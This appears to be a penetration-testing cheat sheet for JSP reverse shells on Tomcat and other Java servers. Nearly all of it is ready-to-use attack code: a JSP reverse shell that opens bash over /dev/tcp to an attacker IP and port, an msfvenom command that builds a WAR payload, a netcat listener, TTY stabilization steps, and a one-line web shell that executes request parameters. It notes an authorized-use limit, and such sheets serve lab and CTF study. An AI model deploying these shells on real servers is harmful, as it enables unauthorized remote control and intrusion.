# JSP Reverse Shell

Use this reverse shell in CTFs or authorized ethical hacking engagements only.

For Tomcat and other Java app servers. Drop the `.jsp` where it will be served, or deploy a `.war` through the Tomcat manager.

## Usage
Copy the block below into a new file, for example `shell.jsp`, and set your IP and port.

```jsp
<%
    Runtime.getRuntime().exec(new String[]{"/bin/bash","-c","bash -i >& /dev/tcp/IP/PORT 0>&1"});
%>
```

If you have manager access, build a deployable WAR instead.

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=IP LPORT=PORT -f war -o shell.war
```

Deploy `shell.war` through the Tomcat manager, then request `http://TARGET:8080/shell/` to trigger it.

Start a netcat listener on any available port.

```bash
nc -lvnp PORT
```

## Stabilization
Turn the raw shell into an interactive TTY. Run these in order.

1. Spawn a pty on the target. If Python is missing, fall back to `script -qc /bin/bash /dev/null`.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

2. Background it with Ctrl+Z. On your local box, drop into raw mode and foreground it, then press Enter twice.

```bash
stty raw -echo; fg
```

3. Set the terminal type and size. Read your real values with `stty -a` in a separate local terminal.

```bash
export TERM=xterm
stty rows <ROWS> cols <COLS>
```

You now have a stable shell ready for enumeration and privilege escalation.

## Injection variant (privilege escalation)

A `.jsp` you can write runs as the tomcat user, so it is a foothold rather than a privesc. Take escalation from there with the routing sheet.

Web shell, call with `?c=id`, output is not returned:

```jsp
<% Runtime.getRuntime().exec(request.getParameter("c")); %>
```

Reverse shell, which does return output:

```jsp
<% Runtime.getRuntime().exec(new String[]{"/bin/bash","-c","bash -i >& /dev/tcp/IP/PORT 0>&1"}); %>
```
